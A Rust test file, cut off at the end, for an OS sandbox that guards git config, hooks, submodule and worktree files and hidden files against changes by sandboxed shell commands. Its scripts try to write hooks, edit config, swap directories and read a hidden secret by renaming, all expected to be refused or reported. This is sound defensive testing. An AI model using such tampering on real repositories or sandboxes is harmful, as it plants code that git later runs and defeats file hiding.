fn an_absent_file_that_says_which_configuration_git_reads_is_refused_on_macos_and_reported_on_linux() {
    let (_d, r) = root();
    std::fs::create_dir(r.join(".git")).unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let landlock = cfg!(target_os = "macos") || landlock_abi(&mut h).is_some();
    for roots in [false, true] {
        if roots && !landlock {
            continue;
        }
        for rel in [".git/config", ".git/commondir", ".git/config.worktree"] {
            for script in [format!("echo x > {rel}"), format!("echo x > .git/other && mv .git/other {rel}")] {
                let args = json!({ "argv": ["sh", "-c", script], "cwd": r });
                let d = if roots {
                    run_envelope(&mut h, args, json!({ "write": "roots", "exec": "any" })).1
                } else {
                    h.run(args).1
                };
                let at = format!("{script} (roots: {roots}): {d}");
                if cfg!(target_os = "macos") {
                    assert_ne!(d["code"], 0, "{at}");
                    assert!(!r.join(rel).exists(), "{at}");
                    assert_eq!(d["protectedChanged"], json!([]), "{at}");
                } else {
                    assert_eq!(d["code"], 0, "{at}");
                    assert_eq!(changes(&d["protectedChanged"]), vec![(rel.into(), "created".into())], "{at}");
                    std::fs::remove_file(r.join(rel)).unwrap();
                }
            }
        }
    }
    h.close();
}

/// Runs `script` in `cwd` under today's floor, or under `write: "roots"`.
fn sh_under(h: &mut Host, cwd: &std::path::Path, script: &str, roots: bool) -> Value {
    let args = json!({ "argv": ["sh", "-c", script], "cwd": cwd });
    if roots { run_envelope(h, args, json!({ "write": "roots", "exec": "any" })).1 } else { h.run(args).1 }
}

/// A repository `r` with a commit, a submodule `sub`, a linked worktree `wt` and a linked worktree `subwt` of the
/// submodule, all inside `r`, which is not under a `.git` of anyone else's. The submodule's origin is `lib`.
fn repository_with_a_submodule_and_worktrees(r: &std::path::Path, lib: &std::path::Path) {
    let git = |cwd: &std::path::Path, args: &[&str]| {
        let mut c = Command::new("git");
        let ok = c.args(ID).args(["-c", "protocol.file.allow=always"]).args(args).current_dir(cwd).status().unwrap();
        assert!(ok.success(), "git {args:?}");
    };
    for d in [lib, r] {
        git(d, &["init", "-q"]);
        std::fs::write(d.join("a"), "a\n").unwrap();
        git(d, &["add", "a"]);
        git(d, &["commit", "-q", "-m", "first"]);
    }
    git(r, &["submodule", "--quiet", "add", lib.to_str().unwrap(), "sub"]);
    git(r, &["commit", "-q", "-m", "sub"]);
    git(r, &["worktree", "add", "-q", r.join("wt").to_str().unwrap()]);
    git(&r.join("sub"), &["worktree", "add", "-q", r.join("subwt").to_str().unwrap()]);
    std::fs::create_dir(r.join("d")).unwrap();
}

/// On macOS a call makes no directory that holds protected names, by `mkdir` or by moving one there, and removes or
/// swaps out none: `.git` at any depth, an entry of `modules` or `worktrees` in a `.git`, nested ones included, and
/// `.config` at a root's top. `.config` deeper is made freely.
#[cfg(target_os = "macos")]
#[test]
fn a_directory_that_holds_protected_names_is_not_made_or_moved_into_place_on_macos() {
    let (_d, r) = root();
    let (_l, lib) = root();
    repository_with_a_submodule_and_worktrees(&r, &lib);
    std::fs::create_dir_all(r.join(".git/modules/sub/modules")).unwrap();
    std::fs::create_dir(r.join("d/n")).unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let names = [
        "d/n/.git",
        "d/n/.GIT",
        ".git/modules/new",
        ".git/modules/sub/modules/new",
        ".git/modules/sub/worktrees/new",
        ".git/worktrees/new",
        ".git/worktrees/wt/modules",
        ".config",
    ];
    for roots in [false, true] {
        // A plain file takes no entry's name either.
        let d = sh_under(&mut h, &r, "echo x > .git/modules/new", roots);
        assert_ne!(d["code"], 0, "a file (roots: {roots}): {d}");
        assert!(!r.join(".git/modules/new").exists(), "a file (roots: {roots})");
        for name in names {
            for script in [
                format!("mkdir {name}"),
                format!("ln -s d {name}"),
                format!("mkdir -p d/s/git && echo x > d/s/kept && mv d/s {name}"),
            ] {
                let d = sh_under(&mut h, &r, &script, roots);
                assert_ne!(d["code"], 0, "{script} (roots: {roots}): {d}");
                assert!(std::fs::symlink_metadata(r.join(name)).is_err(), "{script} (roots: {roots})");
            }
            // The refusal is of the name: the same directory goes to a free one.
            let d = sh_under(&mut h, &r, "test -f d/s/kept && mv d/s d/free && rm -r d/free", roots);
            assert_eq!(d["code"], 0, "{name} (roots: {roots}): {d}");
        }
        for name in [".git/modules/sub", ".git/worktrees/wt"] {
            let d = sh_under(&mut h, &r, &format!("mv {name} d/away"), roots);
            assert_ne!(d["code"], 0, "mv {name} (roots: {roots}): {d}");
            assert!(r.join(name).join("HEAD").exists(), "mv {name} (roots: {roots})");
        }
        // Named in SANDBOX.md: in a submodule, a branch that needs a new `refs/heads/modules` or `refs/heads/worktrees`.
        for branch in ["modules/x", "worktrees/x"] {
            let d = sh_under(&mut h, &r.join("sub"), &format!("git branch {branch}"), roots);
            assert_ne!(d["code"], 0, "{branch} (roots: {roots}): {d}");
        }
        let d = sh_under(&mut h, &r, &format!("git branch modules/{roots}"), roots);
        assert_eq!(d["code"], 0, "modules/{roots} in the root's own repository: {d}");
        let d = sh_under(&mut h, &r, &format!("mkdir -p d/{roots}/.config"), roots);
        assert_eq!(d["code"], 0, "a deeper .config (roots: {roots}): {d}");
    }
    // Packing the refs removes the empty folder, so the next branch needs it made again.
    let sub = r.join("sub");
    let git = |args: &[&str]| assert!(Command::new("git").args(args).current_dir(&sub).status().unwrap().success());
    git(&["branch", "modules/one"]);
    let d = sh_under(&mut h, &sub, "git branch modules/two", false);
    assert_eq!(d["code"], 0, "a second branch: {d}");
    git(&["pack-refs", "--all", "--prune"]);
    assert!(!r.join(".git/modules/sub/refs/heads/modules").exists(), "the folder is still there");
    let d = sh_under(&mut h, &sub, "git branch modules/three", false);
    assert_ne!(d["code"], 0, "a branch after packing: {d}");
    h.close();
}

/// The names that run code later are held in each repository the root's own keeps, as in the root's: a submodule's, one
/// with a slash in its name, a worktree's. Git's own work in the slashed one goes on.
#[test]
fn the_protected_names_of_submodules_and_worktrees_are_read_only_and_git_works_in_them() {
    let (_d, r) = root();
    let (_l, lib) = root();
    repository_with_a_submodule_and_worktrees(&r, &lib);
    submodule_with_a_slash(&r, &lib);
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let landlock = cfg!(target_os = "macos") || landlock_abi(&mut h).is_some();
    let held = [
        ".git/modules/sub/config",
        ".git/modules/libs/x/config",
        ".git/worktrees/wt/commondir",
        ".git/modules/sub/worktrees/subwt/commondir",
    ];
    for roots in [false, true] {
        if roots && !landlock {
            continue;
        }
        for rel in held {
            let was = std::fs::read_to_string(r.join(rel)).unwrap();
            for script in [
                format!("echo >> {rel}"),
                format!("rm -f {rel}"),
                format!("cp {rel} {rel}.new && mv -f {rel}.new {rel}"),
                format!("mv {rel} {rel}.away"),
            ] {
                let d = sh_under(&mut h, &r, &script, roots);
                assert_ne!(d["code"], 0, "{script} (roots: {roots}): {d}");
                assert_eq!(std::fs::read_to_string(r.join(rel)).unwrap(), was, "{script} (roots: {roots})");
                assert_eq!(d["protectedChanged"], json!([]), "{script} (roots: {roots})");
            }
        }
        for repo in [".git/modules/sub", ".git/modules/libs/x"] {
            let d = sh_under(&mut h, &r, &format!("echo x > {repo}/hooks/new"), roots);
            assert_ne!(d["code"], 0, "{repo}/hooks/new (roots: {roots}): {d}");
        }
        // An absent name: refused on macOS; on Linux made, and `done` says so.
        let absent = ".git/worktrees/wt/config.worktree";
        let d = sh_under(&mut h, &r, &format!("echo > {absent}"), roots);
        if cfg!(target_os = "macos") {
            assert_ne!(d["code"], 0, "{absent} (roots: {roots}): {d}");
        } else {
            assert_eq!(d["code"], 0, "{absent} (roots: {roots}): {d}");
            assert_eq!(d["protectedChanged"], json!([{ "root": r, "name": absent, "change": "created" }]));
            std::fs::remove_file(r.join(absent)).unwrap();
        }
        let commit = format!("git {} commit -q --allow-empty -m next", ID.join(" "));
        for script in [commit, format!("git branch a/b/{roots}"), "git gc -q".into(), "git status --short".into()] {
            let d = sh_under(&mut h, &r.join("x"), &script, roots);
            assert_eq!(d["code"], 0, "{script} (roots: {roots}): {d} {}", text(&h.read_all(&d["stderr"])));
        }
    }
    h.close();
}

/// A root hundreds of letters deep has the bounds of a short one: its calls start, and the names that run code later,
/// the names at its top under `write: "roots"` and what a hide rule names are held at their full paths.
#[test]
fn a_root_with_a_long_path_starts_its_calls_and_holds_the_same_names() {
    for deep in [0, 3, 7] {
        let (_d, top) = root();
        let (_l, lib) = root();
        let r = (0..deep).fold(top, |p, i| p.join("abcdefghij".chars().cycle().skip(i).take(110).collect::<String>()));
        std::fs::create_dir_all(&r).unwrap();
        repository_with_a_submodule_and_worktrees(&r, &lib);
        // A root of its own whose git directory lies under no `.git`.
        let sep = ["init", "-q", "--separate-git-dir", "gd", "sep"];
        assert!(Command::new("git").args(sep).current_dir(&r).status().unwrap().success());
        std::fs::write(r.join("d/secret.txt"), "HIDDEN\n").unwrap();
        std::fs::write(r.join("d/secret.txx"), "SHOWN\n").unwrap();
        let mut h = Host::start();
        if !h.sandbox_available() {
            return h.close();
        }
        h.ok("configure", json!({ "roots": [r, r.join("sep")] }));
        let landlock = cfg!(target_os = "macos") || landlock_abi(&mut h).is_some();
        for roots in [false, true] {
            if roots && !landlock {
                continue;
            }
            let d = sh_under(&mut h, &r, "echo x > d/plain && git status --short && git -C sep status --short", roots);
            assert_eq!(d["code"], 0, "{deep} (roots: {roots}): {d} {}", text(&h.read_all(&d["stderr"])));
            for rel in [".git/config", ".git/modules/sub/config", ".git/worktrees/wt/commondir", "gd/config"] {
                let was = std::fs::read(r.join(rel)).unwrap();
                let d = sh_under(&mut h, &r, &format!("echo >> {rel}"), roots);
                assert_ne!(d["code"], 0, "{rel} (roots: {roots}): {d}");
                assert_eq!(std::fs::read(r.join(rel)).unwrap(), was, "{rel} (roots: {roots})");
            }
            let d = sh_under(&mut h, &r, &format!("echo x > new-{roots}"), roots);
            assert_eq!(d["code"] == 0, !roots, "{deep} (roots: {roots}): {d}");
        }
        // A pattern has at most 512 characters, so the deepest root can have none.
        for pattern in ["d/secret.txt", "*/secret.t*t"].iter().filter(|_| deep < 7) {
            let hide = json!([{ "id": "h1", "effect": "hide", "pattern": r.join(pattern) }]);
            let argv = json!(["sh", "-c", "cat d/secret.txt; cat d/secret.txx"]);
            let (_, d) = h.run(json!({ "argv": argv, "cwd": r, "hideList": hide }));
            assert_eq!(text(&h.read_all(&d["stdout"])), "SHOWN\n", "{deep}, {pattern}: {d}");
        }
        h.close();
    }
}

/// pin: on macOS a hide pattern with hundreds of letters after its first `*`, or dozens of `?`, fits no string of a
/// profile, and stops the call before it runs. The rule is not left out. The same for a path: `sbpl.rs`'s own tests.
#[cfg(target_os = "macos")]
#[test]
fn a_rule_too_long_for_a_profile_stops_the_call() {
    let (_d, top) = root();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [top] }));
    for (c, n, code) in [("a", 200, 0), ("a", 300, 65), ("?", 50, 0), ("?", 70, 65)] {
        let pattern = format!("{}/*{}", top.display(), c.repeat(n));
        let hide = json!([{ "id": "h1", "effect": "hide", "pattern": pattern }]);
        let (_, d) = h.run(json!({ "argv": ["sh", "-c", "echo ran"], "cwd": top, "hideList": hide }));
        let ran = if code == 0 { "ran\n" } else { "" };
        assert_eq!((&d["code"], text(&h.read_all(&d["stdout"])).as_str()), (&json!(code), ran), "{c} {n}: {d}");
        let refused = json!({ "code": "SandboxFailed", "message": "the OS sandbox did not start the program" });
        assert_eq!(d["error"], if code == 0 { Value::Null } else { refused }, "{c} {n}: {d}");
    }
    h.close();
}

/// pin: on macOS a profile longer than the system takes as arguments stops the call before it runs, with all of its rules
/// or none of them.
#[cfg(target_os = "macos")]
#[test]
fn a_profile_too_long_for_an_argument_stops_the_call() {
    let (_d, top) = root();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [top] }));
    let rules = |n: usize| -> Value {
        let long = format!("{}/{}/{}", top.display(), "a".repeat(190), "b".repeat(190));
        (0..n).map(|i| json!({ "id": format!("h{i}"), "effect": "hide", "pattern": format!("{long}/{i}") })).collect()
    };
    let call = |n| json!({ "argv": ["sh", "-c", "echo ran > ran"], "cwd": top, "hideList": rules(n) });
    let (_, d) = h.run(call(10));
    assert_eq!(d["code"], 0, "{d}");
    std::fs::remove_file(top.join("ran")).unwrap();
    let id = h.ok("spawn", call(500))["id"].clone();
    let e = h.call("start", json!({ "id": id })).unwrap_err();
    assert_eq!(e.0, "SandboxFailed", "{e:?}");
    assert!(!top.join("ran").exists(), "{e:?}");
    h.close();
}

/// The script that renames `from` to `to`, and nothing else: `mv` copies and removes where the rename is refused.
fn rename(from: &str, to: &str) -> String {
    format!("perl -e 'rename($ARGV[0], $ARGV[1]) or die $!' {from} {to}")
}

/// A folder in `.git/modules` that holds a slashed submodule is no repository, so a call makes and moves nothing in it.
#[test]
fn a_folder_between_kept_repositories_takes_no_new_name() {
    let (_d, r) = root();
    let (_l, lib) = root();
    repository_with_a_submodule_and_worktrees(&r, &lib);
    submodule_with_a_slash(&r, &lib);
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let landlock = cfg!(target_os = "macos") || landlock_abi(&mut h).is_some();
    let gone = ".git/modules/libs/gone";
    for roots in [false, true] {
        if roots && !landlock {
            continue;
        }
        for script in [
            format!("mkdir {gone}"),
            format!("ln -s ../../../d {gone}"),
            format!("mkdir -p d/s/git && echo x > d/s/kept && mv d/s {gone}"),
        ] {
            let d = sh_under(&mut h, &r, &script, roots);
            assert_ne!(d["code"], 0, "{script} (roots: {roots}): {d}");
            assert!(std::fs::symlink_metadata(r.join(gone)).is_err(), "{script} (roots: {roots})");
        }
        for name in [".git/modules/libs/x", ".git/modules/libs"] {
            for to in ["d/away".to_string(), format!("{name}.away")] {
                let d = sh_under(&mut h, &r, &rename(name, &to), roots);
                assert_ne!(d["code"], 0, "{name} to {to} (roots: {roots}): {d}");
                assert!(r.join(".git/modules/libs/x/HEAD").exists(), "{name} to {to} (roots: {roots})");
            }
        }
    }
    h.close();
}

/// Where a repository keeps a worktree, a call neither adds one beside it nor takes an entry away.
// pin: on macOS the names of the entries are held by the profile's rule for `.git/worktrees/<x>` as well, so there this
// row passes by either rule; the read-only bind it is about is Linux's.
#[test]
fn a_call_neither_adds_a_worktree_beside_a_kept_one_nor_prunes_an_entry() {
    let (_d, r) = root();
    let (_l, lib) = root();
    repository_with_a_submodule_and_worktrees(&r, &lib);
    git_in(&r, &["worktree", "add", "-q", "d/gone"]);
    std::fs::remove_dir_all(r.join("d/gone")).unwrap();
    let entries = || {
        let mut names: Vec<_> =
            std::fs::read_dir(r.join(".git/worktrees")).unwrap().map(|e| e.unwrap().file_name()).collect();
        names.sort();
        names
    };
    let was = entries();
    assert_eq!(was, ["gone", "wt"]);
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let landlock = cfg!(target_os = "macos") || landlock_abi(&mut h).is_some();
    for roots in [false, true] {
        if roots && !landlock {
            continue;
        }
        let d = sh_under(&mut h, &r, &format!("git worktree add -q -b new-{roots} d/new"), roots);
        assert_ne!(d["code"], 0, "add (roots: {roots}): {d}");
        assert_eq!(entries(), was, "add (roots: {roots})");
        sh_under(&mut h, &r, "git worktree prune", roots);
        assert_eq!(entries(), was, "prune (roots: {roots})");
    }
    h.close();
}

/// Runs git outside the sandbox, as the person does.
fn git_in(at: &std::path::Path, args: &[&str]) {
    let ok = Command::new("git").args(ID).args(args).current_dir(at).status().unwrap().success();
    assert!(ok, "git {args:?} in {}", at.display());
}

fn commit_of(at: &std::path::Path, name: &str) -> String {
    let out = Command::new("git").args(["rev-parse", "--verify", "-q", name]).current_dir(at).output().unwrap();
    text(&out.stdout).trim().to_string()
}

/// A branch may be called like a held name, in a submodule as in the root's own repository: fetched beside another one
/// when it is new and when it moved, made, committed to and pulled.
#[test]
fn a_branch_called_like_a_held_name_works_in_a_submodule_and_in_the_roots_repository() {
    let (_d, r) = root();
    let (_l, lib) = root();
    let (_o, own) = root();
    repository_with_a_submodule_and_worktrees(&r, &lib);
    git_in(&own, &["clone", "-q", lib.to_str().unwrap(), "."]);
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    println!("{}", text(&Command::new("git").arg("--version").output().unwrap().stdout));
    h.ok("configure", json!({ "roots": [r, own] }));
    let landlock = cfg!(target_os = "macos") || landlock_abi(&mut h).is_some();
    let id = ID.join(" ");
    for (at, roots) in [(r.join("sub"), false), (own.clone(), false), (r.join("sub"), true), (own.clone(), true)] {
        if roots && !landlock {
            continue;
        }
        let ok = |h: &mut Host, script: &str| {
            let d = sh_under(h, &at, script, roots);
            let said = text(&h.read_all(&d["stderr"]));
            assert_eq!(d["code"], 0, "{script} in {} (roots: {roots}): {said}", at.display());
        };
        for held in ["hooks", "config"] {
            let n = format!("{held}-{roots}-{}", at.ends_with("sub"));
            let (named, other) = (format!("{n}/{held}"), format!("{n}/other"));
            for _ in ["new", "moved"] {
                git_in(&lib, &["commit", "-q", "--allow-empty", "-m", "next"]);
                for b in [&named, &other] {
                    git_in(&lib, &["branch", "-f", b, "HEAD"]);
                }
                ok(&mut h, "git fetch -q");
                for b in [&named, &other] {
                    assert_eq!(commit_of(&at, &format!("origin/{b}")), commit_of(&lib, b), "{b}");
                }
            }
            ok(&mut h, &format!("git checkout -q -b mine/{n}/{held} && git {id} commit -q --allow-empty -m one"));
            ok(&mut h, &format!("git {id} commit -q --allow-empty -m two && git pack-refs --all --prune"));
            ok(&mut h, &format!("git {id} commit -q --allow-empty -m three"));
            // The branch is renamed; what git then writes to the held `config` is refused, as for any name.
            let d = sh_under(&mut h, &at, &format!("git branch t && git branch -m t to/{n}/{held}"), roots);
            assert_eq!(d["code"], 128, "{d}");
            assert!(!commit_of(&at, &format!("to/{n}/{held}")).is_empty() && commit_of(&at, "refs/heads/t").is_empty());
            git_in(
                &at,
                &["checkout", "-q", "--no-track", "-b", &format!("pull/{n}/{held}"), &format!("origin/{named}")],
            );
            git_in(&lib, &["commit", "-q", "--allow-empty", "-m", "next"]);
            git_in(&lib, &["branch", "-f", &named, "HEAD"]);
            let d = sh_under(&mut h, &at, &format!("git pull -q --ff-only origin {named}"), roots);
            assert_eq!(d["code"], 0, "pull (roots: {roots}): {}", text(&h.read_all(&d["stderr"])));
            assert_eq!(commit_of(&at, "HEAD"), commit_of(&lib, &named));
        }
    }
    h.close();
}

/// A repository among a submodule's branches: one there before a call has its names held and stays in place, one a call
/// makes is named in `done`, and held for the next call. Git takes neither for a submodule.
#[test]
fn a_repository_among_a_submodules_branches_is_held_from_the_next_call_on_and_reported() {
    let (_d, r) = root();
    let (_l, lib) = root();
    repository_with_a_submodule_and_worktrees(&r, &lib);
    let refs = ".git/modules/sub/refs";
    git_in(&r, &["init", "-q", "--bare", &format!("{refs}/x")]);
    std::fs::create_dir_all(r.join(refs).join("x/hooks")).unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let landlock = cfg!(target_os = "macos") || landlock_abi(&mut h).is_some();
    let held = |h: &mut Host, at: &str, roots: bool| {
        let was = std::fs::read_to_string(r.join(at).join("config")).unwrap();
        for script in [
            format!("echo >> {at}/config"),
            format!("rm -f {at}/config"),
            format!("echo x > {at}/hooks/new"),
            rename(at, "d/away"),
            rename(at, &format!("{at}.away")),
            rename(refs, "d/away"),
        ] {
            let d = sh_under(h, &r, &script, roots);
            assert_ne!(d["code"], 0, "{script} (roots: {roots}): {d}");
            assert_eq!(std::fs::read_to_string(r.join(at).join("config")).unwrap(), was, "{script} (roots: {roots})");
            assert_eq!(d["protectedChanged"], json!([]), "{script} (roots: {roots})");
        }
    };
    for (roots, new) in [(false, "y"), (true, "z")] {
        if roots && !landlock {
            continue;
        }
        held(&mut h, &format!("{refs}/x"), roots);
        let at = format!("{refs}/{new}");
        let d = sh_under(&mut h, &r, &format!("git init -q --bare {at} && mkdir -p {at}/hooks"), roots);
        assert_eq!(d["code"], 0, "{at} (roots: {roots}): {}", text(&h.read_all(&d["stderr"])));
        let made = [(format!("{at}/config"), "created".into()), (format!("{at}/hooks"), "created".into())];
        assert_eq!(changes(&d["protectedChanged"]), made, "(roots: {roots})");
        held(&mut h, &at, roots);
    }
    let mut modules = std::fs::read_to_string(r.join(".gitmodules")).unwrap();
    modules.push_str(&format!("[submodule \"sub/refs/x\"]\n\tpath = other\n\turl = {}\n", lib.display()));
    std::fs::write(r.join(".gitmodules"), modules).unwrap();
    git_in(&r, &["update-index", "--add", "--cacheinfo", &format!("160000,{},other", commit_of(&lib, "HEAD"))]);
    let update = ["-c", "protocol.file.allow=always", "submodule", "update", "--init", "other"];
    let out = Command::new("git").args(update).current_dir(&r).output().unwrap();
    assert!(!out.status.success() && text(&out.stderr).contains("is inside git dir"), "{}", text(&out.stderr));
    h.close();
}

/// The names git reads code or settings from are held in the repository at `store`, and in what it keeps when
/// `keeps`; it keeps its place, and git's own work in `at` goes on.
fn store_is_held(h: &mut Host, r: &Path, at: &str, keeps: bool) {
    let landlock = cfg!(target_os = "macos") || landlock_abi(h).is_some();
    let mut names = vec!["store/config"];
    if keeps {
        names.extend(["store/modules/sub/config", "store/worktrees/wt/commondir"]);
    }
    std::fs::create_dir_all(r.join("d")).unwrap();
    std::fs::create_dir_all(r.join("store/hooks")).unwrap();
    for roots in [false, true] {
        if roots && !landlock {
            continue;
        }
        for name in &names {
            let was = std::fs::read_to_string(r.join(name)).unwrap();
            for script in [format!("echo >> {name}"), format!("rm -f {name}"), rename(name, "d/away")] {
                let d = sh_under(h, r, &script, roots);
                assert_ne!(d["code"], 0, "{script} (roots: {roots}): {d}");
                assert_eq!(std::fs::read_to_string(r.join(name)).unwrap(), was, "{script} (roots: {roots})");
                assert_eq!(d["protectedChanged"], json!([]), "{script} (roots: {roots})");
            }
        }
        for script in ["echo x > store/hooks/new".to_string(), rename("store", "d/away"), rename("store", "store.away")]
        {
            let d = sh_under(h, r, &script, roots);
            assert_ne!(d["code"], 0, "{script} (roots: {roots}): {d}");
            assert!(r.join("store/HEAD").exists(), "{script} (roots: {roots})");
        }
        let id = ID.join(" ");
        for script in [
            format!("git {id} commit -q --allow-empty -m next"),
            format!("git branch b/{roots}/{keeps}"),
            "git status --short".into(),
        ] {
            let d = sh_under(h, &r.join(at), &script, roots);
            assert_eq!(d["code"], 0, "{script} in {at} (roots: {roots}): {}", text(&h.read_all(&d["stderr"])));
        }
    }
}

/// A repository at `store` whose work tree is `tree`, with a submodule there and a linked worktree at `wt`.
fn store_with_a_submodule_and_a_worktree(r: &Path, lib: &Path) {
    git_in(lib, &["init", "-q"]);
    git_in(lib, &["commit", "-q", "--allow-empty", "-m", "first"]);
    git_in(r, &["init", "-q", "--separate-git-dir", r.join("store").to_str().unwrap(), "tree"]);
    let tree = r.join("tree");
    let add = ["-c", "protocol.file.allow=always", "submodule", "--quiet", "add", lib.to_str().unwrap(), "sub"];
    git_in(&tree, &add);
    git_in(&tree, &["commit", "-q", "-m", "sub"]);
    git_in(&tree, &["worktree", "add", "-q", r.join("wt").to_str().unwrap()]);
}

// guards: a root whose `.git` is a file that names a directory of another name.
#[test]
fn the_names_are_held_in_the_repository_a_roots_git_file_names() {
    let (_d, r) = root();
    let (_l, lib) = root();
    store_with_a_submodule_and_a_worktree(&r, &lib);
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r, r.join("tree")] }));
    store_is_held(&mut h, &r, "tree", true);
    h.close();
}

// guards: a root that is a linked worktree, whose main repository lies in another root.
#[test]
fn the_names_are_held_in_the_main_repository_of_a_root_that_is_a_worktree() {
    let (_d, r) = root();
    let (_l, lib) = root();
    store_with_a_submodule_and_a_worktree(&r, &lib);
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r, r.join("wt")] }));
    store_is_held(&mut h, &r, "wt", true);
    h.close();
}

// guards: a root whose `.git` is a symlink to a directory of another name.
#[test]
fn the_names_are_held_in_the_repository_a_roots_git_symlink_names() {
    let (_d, r) = root();
    git_in(&r, &["init", "-q"]);
    git_in(&r, &["commit", "-q", "--allow-empty", "-m", "first"]);
    std::fs::rename(r.join(".git"), r.join("store")).unwrap();
    std::os::unix::fs::symlink("store", r.join(".git")).unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    store_is_held(&mut h, &r, ".", false);
    // On macOS neither directory that would keep repositories is made there, as none is in a `.git`.
    if cfg!(target_os = "macos") {
        for (keeper, roots) in [("modules", false), ("modules", true), ("worktrees", false), ("worktrees", true)] {
            let d = sh_under(&mut h, &r, &format!("mkdir store/{keeper}"), roots);
            assert_ne!(d["code"], 0, "mkdir store/{keeper} (roots: {roots}): {d}");
            assert!(!r.join("store").join(keeper).exists(), "store/{keeper} (roots: {roots})");
        }
    }
    h.close();
}

// guards: a repository that is a protected name of its root, or holds one: that name stays read-only.
#[test]
fn a_repository_that_is_or_holds_a_protected_name_leaves_it_held() {
    for to in [".", ".vscode"] {
        let (_d, r) = root();
        std::fs::create_dir(r.join(".vscode")).unwrap();
        for f in [".envrc", ".vscode/settings.json", "HEAD", "plain"] {
            std::fs::write(r.join(f), "kept\n").unwrap();
        }
        std::fs::write(r.join(".git"), format!("gitdir: {to}\n")).unwrap();
        let mut h = Host::start();
        if !h.sandbox_available() {
            return h.close();
        }
        h.ok("configure", json!({ "roots": [r] }));
        let landlock = cfg!(target_os = "macos") || landlock_abi(&mut h).is_some();
        for roots in [false, true] {
            if roots && !landlock {
                continue;
            }
            for f in [".envrc", ".vscode/settings.json", ".git"] {
                let was = std::fs::read_to_string(r.join(f)).unwrap();
                let d = sh_under(&mut h, &r, &format!("echo x >> {f}"), roots);
                assert_ne!(d["code"], 0, "{f} with gitdir {to} (roots: {roots}): {d}");
                assert_eq!(std::fs::read_to_string(r.join(f)).unwrap(), was, "{f} with gitdir {to} (roots: {roots})");
            }
            let d = sh_under(&mut h, &r, "echo x >> plain", roots);
            assert_eq!(d["code"], 0, "plain with gitdir {to} (roots: {roots}): {d}");
        }
        h.close();
    }
}

// guards: a hidden file in a kept repository: the directory above it keeps its place, so the file stays unreadable.
#[test]
fn a_directory_above_a_hidden_file_in_a_submodules_repository_keeps_its_place() {
    let (_d, r) = root();
    let (_l, lib) = root();
    repository_with_a_submodule_and_worktrees(&r, &lib);
    let info = ".git/modules/sub/info";
    std::fs::create_dir_all(r.join(info)).unwrap();
    std::fs::write(r.join(info).join("x"), "SECRET\n").unwrap();
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let hide = json!([{ "id": "h1", "effect": "hide", "pattern": r.join(info).join("x") }]);
    let script = format!("{}; cat {info}.away/x {info}/x", rename(info, &format!("{info}.away")));
    let (_, d) = h.run(json!({ "argv": ["sh", "-c", script], "cwd": r, "hideList": hide }));
    assert!(!text(&h.read_all(&d["stdout"])).contains("SECRET"), "{d}");
    assert!(r.join(info).join("x").exists(), "{d}");
    h.close();
}

/// A repository among a submodule's branches whose `HEAD` a call removes, which is git's own to write, is one no more:
/// that call's `done` names the `HEAD`. It is one again when a call gives it a `HEAD`, and `done` names what is in it. A
/// `HEAD` written anew, and what goes from a directory that is no repository, are not named.
#[test]
fn a_repository_among_branches_that_loses_its_head_is_reported_when_it_has_one_again() {
    let (_d, r) = root();
    let (_l, lib) = root();
    repository_with_a_submodule_and_worktrees(&r, &lib);
    let at = ".git/modules/sub/refs/x";
    git_in(&r, &["init", "-q", "--bare", at]);
    let mut h = Host::start();
    if !h.sandbox_available() {
        return h.close();
    }
    h.ok("configure", json!({ "roots": [r] }));
    let landlock = cfg!(target_os = "macos") || landlock_abi(&mut h).is_some();
    for roots in [false, true] {
        if roots && !landlock {
            continue;
        }
        let edit = format!("echo >> {at}/config");
        let made = vec![(format!("{at}/config"), "created".into()), (format!("{at}/hooks"), "created".into())];
        let made_again = made.clone();
        let gone = |n: &str| vec![(format!("{at}/{n}"), "removed".to_string())];
        for (script, works, reported) in [
            (format!("cp {at}/HEAD {at}/new && mv {at}/new {at}/HEAD"), true, vec![]),
            (format!("rm {at}/HEAD && echo 'ref: refs/heads/main' > {at}/HEAD"), true, vec![]),
            (format!("rm {at}/HEAD"), true, gone("HEAD")),
            (format!("rm -r {at}/objects && mkdir {at}/objects"), true, vec![]),
            (format!("rm -r {at}/objects"), true, vec![]),
            (format!("mkdir {at}/objects"), true, vec![]),
            (edit.clone(), true, vec![]),
            (format!("echo 'ref: refs/heads/main' > {at}/HEAD"), true, made),
            (edit, false, vec![]),
            (format!("rm -r {at}/objects && echo > {at}/objects"), true, gone("objects")),
            (format!("rm {at}/HEAD"), true, vec![]),
            (format!("echo 'ref: refs/heads/main' > {at}/HEAD"), true, vec![]),
            (format!("rm {at}/objects"), true, vec![]),
            (format!("mkdir {at}/objects"), true, made_again),
        ] {
            let d = sh_under(&mut h, &r, &script, roots);
            assert_eq!(d["code"] == 0, works, "{script} (roots: {roots}): {d}");
            assert_eq!(changes(&d["protectedChanged"]), reported, "{script} (roots: {roots})");
        }
    }
    h.close();
}

/// Branches that together have git's own shape are held as a repository: one more beside them is not moved.
#[test]
fn branches_that_together_look_like_a_repository_are_held_as_one() {
    let (_d, r) = root();
    let (_l, lib) = root();
    repository_with_a_submodule_and_worktrees(&r, &lib);
